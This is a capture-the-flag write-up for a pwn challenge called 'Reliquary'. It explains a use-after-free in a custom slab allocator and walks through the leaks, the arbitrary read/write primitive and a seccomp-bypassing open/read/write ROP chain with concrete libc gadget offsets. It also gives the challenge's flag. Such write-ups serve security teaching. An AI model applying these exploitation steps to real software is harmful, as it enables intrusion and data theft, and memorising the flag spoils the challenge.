# Reliquary — pwn (150)

> An old reliquary service still runs, cataloguing its relics long after the keepers abandoned it. One relic was never meant to leave the vault — retrieve it.
>
> `nc 20.207.193.56 9101`

**Flag:** `BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}`

---

## TL;DR

A menu-driven "relic" service backed by a **custom 48-byte slab allocator** in `.bss`. `discard` frees a relic's node and its data buffer but **forgets to clear the slot pointer** → use-after-free. I turned that UAF into a stable arbitrary read/write by overlapping a relic's data buffer with a still-referenced freed node, leaked PIE/libc/stack, and dropped an `open`/`read`/`write` ROP chain over `main`'s saved return address to defeat the seccomp ORW sandbox.

---

## Recon

Files given: the `reliquary` binary plus `libc.so.6` and `ld-linux-x86-64.so.2`.

```
$ file reliquary
reliquary: ELF 64-bit LSB pie executable, x86-64, dynamically linked,
           interpreter /lib64/ld-linux-x86-64.so.2, stripped

$ ./libc.so.6 | head -1
GNU C Library (Ubuntu GLIBC 2.35-0ubuntu3.19)  # glibc 2.35 / Ubuntu 22.04
```

Mitigations (everything on):

| Mitigation | State |
|---|---|
| PIE | ✅ |
| RELRO | ✅ Full (`BIND_NOW`) |
| Stack canary | ✅ (`__stack_chk_fail`) |
| NX | ✅ |

The imports immediately tell the story — `seccomp_init` / `seccomp_rule_add` / `seccomp_load` + `libseccomp.so.2`. This is a **sandboxed pwn**: we won't get a shell, we'll have to read the flag file directly.

The menu:

```
The Reliquary keeps what the world forgot.

[1]forge [2]inspect [3]reforge [4]discard [5]leave
>
```

## Reversing

The binary is stripped, so I worked straight from `objdump -d -M intel`.

### The seccomp filter

`main` builds a whitelist with default action `SCMP_ACT_KILL` and allows exactly:

```
read(0) write(1) open(2) openat(257) close(3) lseek(8)
fstat(5) newfstatat(262) mmap(9) munmap(11) brk(12)
exit(60) exit_group(231) rt_sigreturn(15)
```

Classic **ORW** jail: no `execve`, no `mprotect`. The win condition is a ROP chain that does `open("flag", 0)` → `read(fd, buf, n)` → `write(1, buf, n)`.

### The allocator

Not glibc malloc — a hand-rolled bump/freelist slab allocator entirely inside `.bss`:

```
0x4040  slots[16]        // relic table (menu indices)
0x40c0  index counter    // bump pointer (max 256)
0x40c8  freelist head    // LIFO singly-linked list
0x40e0  pool[256][0x30]  // 48-byte chunks
```

Every allocation returns a 48-byte chunk, either popped off the freelist (first qword = `next`) or bump-allocated from `pool`. A "relic" is one chunk used as a **node struct**:

```c
struct relic {          // 0x30 bytes
    void *next;         // +0x00  (freelist link when freed)
    size_t len;         // +0x08
    char  *data;        // +0x10  (points at ANOTHER 0x30 chunk)
    ...                 // +0x18
};
```

So `forge` allocates **two** chunks: one for the node, one for its data (length clamped to `1..0x30`).

### The operations

- **forge** – allocate node + data, `read(0, data, len)`, store node in first free slot.
- **inspect** – `write(1, node->data, node->len)` → leak.
- **reforge** – `read(0, node->data, node->len)` → edit in place.
- **discard** – push node **and** data onto the freelist… and that's it.

### The bug

`discard` never zeroes `slots[idx]`:

```c
discard(i):
    node = slots[i];
    node->next = freelist; freelist = node;          // free node
    if (node->data) { *node->data = node; freelist = node->data; }  // free data
    // slots[i] STILL points at the freed node  <-- UAF
```

After a discard the slot is a dangling pointer you can still `inspect` (read) and `reforge` (write).

## Exploitation

### 1. PIE leak

Forge two relics, discard both. Because `discard` links the freed **data** chunk's first qword to its node, inspecting the dangling slot leaks a raw pool pointer:

```
forge R0 (len 0x30)   # node N0=pool+0x00, data D0=pool+0x30
forge R1 (len 0x30)
discard R1
discard R0            # now *D0 == N0 (a .bss pointer)
inspect R0            # node=N0, reads N0->data=D0 -> first qword = N0
```

`leak == pie_base + 0x40e0` → PIE defeated.

### 2. Stable arbitrary read/write (UAF → overlap)

Freelist is LIFO, and nodes and data buffers come from the same pool, so after freeing R1 then R0 the list is:

```
D0 -> N0 -> D1 -> N1
```

Forging a new relic **R2** pops `D0` as its node and `N0` as its data buffer. But `slots[0]` still points at `N0`! So **R2's data buffer === the node that slot 0 reads through.**

That means `reforge(R2)` lets me write arbitrary `len`/`data` fields into the node behind slot 0:

- `reforge(R2)` → set `slot0.len = n`, `slot0.data = addr`
- `inspect(0)`  → **arbitrary read** of `n` bytes at `addr`
- `reforge(0)`  → **arbitrary write** of any length at `addr`

Clean, repeatable, no further allocator interaction.

### 3. libc leak

Full RELRO means the GOT is resolved at startup, so it holds real libc addresses. Arbitrary-read the `puts` GOT slot:

```
libc_base = read64(pie + 0x3f88) - 0x80d70
```

### 4. Stack leak + finding `main`'s return

Arbitrary-read libc `environ` to get a live stack pointer, then scan the stack for the saved return address of `main`. In this glibc, `__libc_start_call_main` calls `main` via `call rax` at `0x29d8e`, so the return value on the stack is `libc_base + 0x29d90`:

```
environ   = read64(libc + 0x222200)
# scan [environ-0x800 .. environ] for the qword == libc + 0x29d90
ret_slot  = <that address>
```

### 5. ROP (ORW)

Gadgets, all from the provided libc:

```
pop rdi ; ret            0x2a3e5
pop rsi ; ret            0x2be51
pop rdx ; pop rbx ; ret  0x90399
pop rax ; ret            0x45e40
syscall ; ret            0x91206
xchg edi, eax ; ret      0x164e3e   # move open()'s fd into rdi
```

I write `"flag.txt\0"` into unused pool space with the arbitrary write, then drop the chain **starting exactly at `ret_slot`** and going up. Because `main`'s canary and saved registers live at *lower* addresses than the return slot, the canary is never touched — picking `[5] leave` runs `main`'s epilogue, passes the canary check, and `ret`s straight into the chain:

```
open("flag.txt", 0)          # rax = fd
xchg edi, eax                # rdi = fd  (no mov rdi,rax gadget in this libc)
read(fd, buf, 0x200)
write(1, buf, 0x200)
exit(0)
```

### Finding the flag filename

My first guesses (`flag`, `/flag`) failed, so I used the ROP to read `/proc/self/cmdline` and `/proc/self/maps` first:

```
/proc/self/cmdline -> "/reliquary"
/proc/self/maps    -> /reliquary mapped, CWD is /
```

The flag was simply **`flag.txt`** in the working directory:

```
$ python exploit.py flag.txt
...
BYPASS_CTF{sl4b_uaf_d3r1v3d_l34ks_orw_345b817a}
```

